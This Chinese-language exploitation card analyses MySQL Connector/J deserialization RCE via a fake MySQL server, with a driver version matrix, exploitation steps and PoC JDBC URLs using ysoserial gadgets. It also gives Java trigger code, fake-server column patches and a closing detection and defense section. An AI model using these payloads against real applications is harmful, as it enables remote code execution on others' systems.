---
id: web-java-deser-mysql-detectcustomcollations-version-range-extension
title: MySQL Connector/J detectCustomCollations 链的利用范围扩展：5.1.19–5.1.48 与 6.x 可达 getObject，5.1.49 修复
type: scenario
domain: web
path: web/java/deserialization
technique: mysql-jdbc-detectcustomcollations-version-matrix
aliases:
- detectCustomCollations 版本区间
- SHOW COLLATION 反序列化
- buildCollationMapping getObject
- mysql-connector 5.1.41 仍可利用
- 5.1.49 修复 autoDeserialize
- ResultSetUtil.resultSetToMap
tags:
- java
- jdbc
- mysql
- deserialization
- autodeserialize
- detectcustomcollations
- version-matrix
- fake-mysql-server
- rce
cve: []
severity: critical
confidence: high
status: verified
affected_versions: detectCustomCollations 路径：5.1.19–5.1.48、6.x（5.1.49 起修复，8.0.x 无 getObject 调用）；ServerStatusDiffInterceptor 路径：5.1.11–6.0.6（statementInterceptors）、8.0.x（queryInterceptors）（原文标记）
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V811
  verified_at: '2026-11-15T11:02:07+08:00'
  notes: 已对照原文与15张截图逐项核对：图04 buildCollationMapping(versionMeetsMinimum(4,1,0)&&getDetectCustomCollations→SHOW COLLATION→Util.resultSetToMap(3,2))、图05 5.1.40→5.1.41 删除 resultSetToMap、图06 5.1.41+ getObject(3)、图14 5.1.48→5.1.49 getObject→getInt 修复、图09/10/13 6.x ResultSetUtil.resultSetToMap(3,2) 且仍受 detectCustomCollations 属性开关（已在正文澄清为无 versionMeetsMinimum 判断）、图12 5.1.10→5.1.11 拦截器初始化提前、图15 连接串矩阵与原文修正一致；图07/08/11 伪服务端第3列改造与 5.1.41/6.x 弹计算器验证。dedup 对 web-java-deserialization-mysql-jdbc-url-autodeserialize-rce 为 likely_duplicate（cosine 0.91），但该通用卡仅覆盖 6.x/8.x 且无 5.1.x 版本矩阵与列位适配，本卡为版本区间扩展与修正，dedup_review 理由成立。原文未给出 CVE，cve 留空。未验证点：PoC 未在本机复跑。
---

## 一句话结论

恶意 MySQL 服务端配合 `autoDeserialize=true` 打 `detectCustomCollations` 时，可利用范围比“5.1.40 之后即失效”的常见认知更宽：5.1.19–5.1.48 与 6.x 都能走到 `getObject` 反序列化，5.1.49 才真正修复；关键差异是 5.1.41–5.1.48 改为直接 `getObject(3)`，伪服务端必须把序列化数据放在 `SHOW COLLATION` 结果集的第 3 列，而 6.x 与旧版经 `resultSetToMap(3, 2)` 读第 2/3 列。

## 原理

- 触发链（连接初始化阶段自动发生）：`ConnectionImpl.loadServerVariables` 执行 `SHOW VARIABLES` → `MysqlIO.sqlQueryDirect` 检测到 `statementInterceptors` 非空 → `invokeStatementInterceptorsPre` → `ServerStatusDiffInterceptor.preProcess` → `populateMapWithSessionStatusValues` → 执行 `SHOW SESSION STATUS` → `Util.resultSetToMap` 对结果列调用 `rs.getObject`。`ResultSetImpl.getObject` 对二进制/BLOB/BIT 列进入 `getObjectDeserializingIfNeeded`：仅当 `autoDeserialize=true` 且前两字节为 `0xAC 0xED`（Java 序列化魔数）时，才 `ObjectInputStream.readObject`。因此伪服务端只要在对应查询的结果集里放序列化 gadget，就能在目标建连时触发。
- detectCustomCollations 链：`ConnectionImpl.buildCollationMapping` 在 `versionMeetsMinimum(4,1,0) && getDetectCustomCollations()` 时执行 `SHOW COLLATION`，结果交 `Util.resultSetToMap(map, results, 3, 2)`，内部 `mappedValues.put(rs.getObject(3), rs.getObject(2))`，两列都会被反序列化。`getObject` 只对二进制类型生效，所以伪服务端需把 gadget 放进声明为二进制/BLOB 的列。
- 版本差异的根因在“结果集列怎么被读取”：
  - 5.1.19–5.1.28：代码尚未引入 `detectCustomCollations` 属性判断，照常调用 `resultSetToMap`，因此仅 `autoDeserialize=true` 即可触发；
  - 5.1.29–5.1.40：加上属性判断，需 `detectCustomCollations=true`，仍走 `Util.resultSetToMap`；
  - 5.1.41–5.1.48：删掉 `Util.resultSetToMap` 调用，改为 `int collationIndex = ((Number) results.getObject(3)).intValue()`，仍对第 3 列 `getObject`，因此仍可利用，但伪服务端第 3 列必须是序列化字节（此前工具默认把 payload 放第 2 列，会“连上但不触发”）；
  - 5.1.49：把 `getObject(3)` 改成 `getInt(3)`，此路径修复；
  - 6.x：`com.mysql.cj.jdbc.ConnectionImpl` 调 `ResultSetUtil.resultSetToMap(map, results, 3, 2)`（与旧 `Util.resultSetToMap` 等价），无 `versionMeetsMinimum` 版本判断（仍受 `detectCustomCollations=true` 属性开关控制），可使用；
  - 8.0.x：`buildCollationMapping` 不再调用 `getObject`，此路径不可用（改用 `queryInterceptors` 路径）。
- ServerStatusDiffInterceptor 路径的版本边界（与上链同 sink、不同触发参数）：`5.1.11–6.0.6` 用 `statementInterceptors`（5.1.x 包名 `com.mysql.jdbc.interceptors`，6.x 包名 `com.mysql.cj.jdbc.interceptors`）；`8.0+` 用 `queryInterceptors`；`5.1.11` 之前拦截器初始化在 `createNewIO` 之后，建连过程中取不到拦截器，不能按同样方式触发（连接后另行执行查询才可能命中）；`5.0.x` 没有该拦截器。

## 触发条件

- 目标 classpath 存在对应版本 MySQL Connector/J，且攻击者能控制 JDBC URL / 数据源连接参数（写入 `autoDeserialize`、`detectCustomCollations`、`statementInterceptors`/`queryInterceptors`）。
- 目标能访问攻击者控制的 MySQL 服务端（或可用的本地管道等不出网变体）。
- 伪服务端按 MySQL 协议回应握手与查询，并在 `SHOW COLLATION`/`SHOW SESSION STATUS` 的结果集中返回序列化 gadget。
- 目标 classpath 有可用 gadget（如 CommonsCollections4 等）。

## 利用步骤

1. 确认驱动版本：看依赖坐标或运行时栈中 `com.mysql.jdbc.ConnectionImpl` / `com.mysql.cj.jdbc.ConnectionImpl` 的包路径区分 5.x/6.x/8.x，再按上文版本矩阵选择 URL 参数。
2. 起伪服务端（如 MySQL_Fake_Server）：`user` 传 `yso_<gadget>_<cmd>` 让服务端选择链与命令。
3. 5.1.41–5.1.48 需改伪服务端 `server.py` 的 `handle_server`，让结果行第 3 列是序列化数据：`yso_` 动态生成分支改为 `ResultSet(("11", content, content))`；`config.json` 分支把 `ResultSet(("11", yso_dict[username], "2333"))` 的 `"2333"` 改为 `yso_dict[username]`。否则驱动 `getObject(3)` 读到的不是序列化对象（工具默认 payload 在第 2 列，会“连上但不触发”）。
4. 用对应版本的连接串（见 PoC）让应用建连，目标在连接初始化阶段自动执行 `SHOW COLLATION`，伪服务端回包中的 gadget 被 `readObject`，命令执行。
5. 5.1.10 及以下的 5.1.x 若建连阶段不触发，可在连接成功后由业务再执行任意查询，利用已初始化的拦截器补触发。

## PoC

版本矩阵（原文修正版，`user` 用 `yso_<链名>_<命令>`）：

```text
# ServerStatusDiffInterceptor 路径
8.x:      jdbc:mysql://H:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=yso_JRE8u20_calc
6.x:      jdbc:mysql://H:3306/test?autoDeserialize=true&statementInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=yso_JRE8u20_calc
5.1.11+:  jdbc:mysql://H:3306/test?autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor&user=yso_JRE8u20_calc
5.1.10-:  同上，连接后需再执行查询
5.0.x:    无 ServerStatusDiffInterceptor

# detectCustomCollations 路径（原文扩展后的结论：5.1.29 以上仅 5.1.49 不可用，6.x 可用）
5.1.29–5.1.48: jdbc:mysql://H:3306/test?detectCustomCollations=true&autoDeserialize=true&user=yso_JRE8u20_calc
5.1.19–5.1.28: jdbc:mysql://H:3306/test?autoDeserialize=true&user=yso_JRE8u20_calc
6.x:           detectCustomCollations=true & autoDeserialize=true，走 ResultSetUtil.resultSetToMap
5.1.49 / 8.0.x: 该路径不可用
```

最小触发代码：

```java
Class.forName("com.mysql.cj.jdbc.Driver");   // 5.x 用 com.mysql.jdbc.Driver
String url = "jdbc:mysql://H:3306/test?detectCustomCollations=true&autoDeserialize=true&user=yso_CommonsCollections4_calc";
DriverManager.getConnection(url);
```

伪服务端列位适配（MySQL_Fake_Server `handle_server`）：

```python
# 5.1.41–5.1.48：驱动取第 3 列，把 payload 放到第 3 个位置
ResultSet(("11", yso_dict[username], yso_dict[username])).write(server_writer)
# ≤5.1.40 / 6.x：resultSetToMap 读第 2、3 列，第 2 列即可
ResultSet(("11", yso_dict[username], "2333")).write(server_writer)
```

## 变体与关联

- 同 sink 入口不同：[[web-java-deserialization-mysql-jdbc-url-autodeserialize-rce]]（URL 完全可控的通用卡）、[[web-java-deser-fastjson-mysql-jdbc-autodeserialize]]（Fastjson 实例化连接类）、[[web-java-deserialization-jdbc-dbname-url-param-smuggling-autodeserialize]]（仅 dbname 可控时的参数走私）、[[web-java-deserialization-fake-mysql-server-protocol-greeting-warnings-blob]]（伪服务端协议完整性要求）。
- 不出网变体：`socketFactory=com.mysql.jdbc.NamedPipeSocketFactory` + 本地管道文件（见 [[web-java-deserialization-mysql-jdbc-namedpipe-proc-fd-no-egress]]）。
- 关联：[[web-java-deserialization-jdbc-url-waf-parser-bypass]]（URL 编码规避 WAF 字面过滤）。
- 边界：5.1.49 起 detectCustomCollations 路径修复；8.0.x 需改走 `queryInterceptors` 路径；无可用 gadget、目标不出网且无法本地投递管道文件时不成立。

## 检测与防御

- 检测：JDBC 连接串/数据源配置中出现 `detectCustomCollations`、`autoDeserialize`、`statementInterceptors`、`queryInterceptors`；应用进程主动外连陌生 3306；异常栈出现 `buildCollationMapping`、`resultSetToMap`、`getObjectDeserializingIfNeeded` 与 `ObjectInputStream.readObject`。
- 防御：禁止把外部输入拼入 JDBC URL 或连接属性，连接参数走服务端白名单；关闭 `autoDeserialize`，不使用自定义拦截器/`socketFactory`；升级到 5.1.49+/8.x 并禁止回退旧驱动；限制应用出网与数据库连接目标。
- 加固：反序列化统一加类白名单过滤器；数据库连接测试/数据源配置功能只允许预置实例。
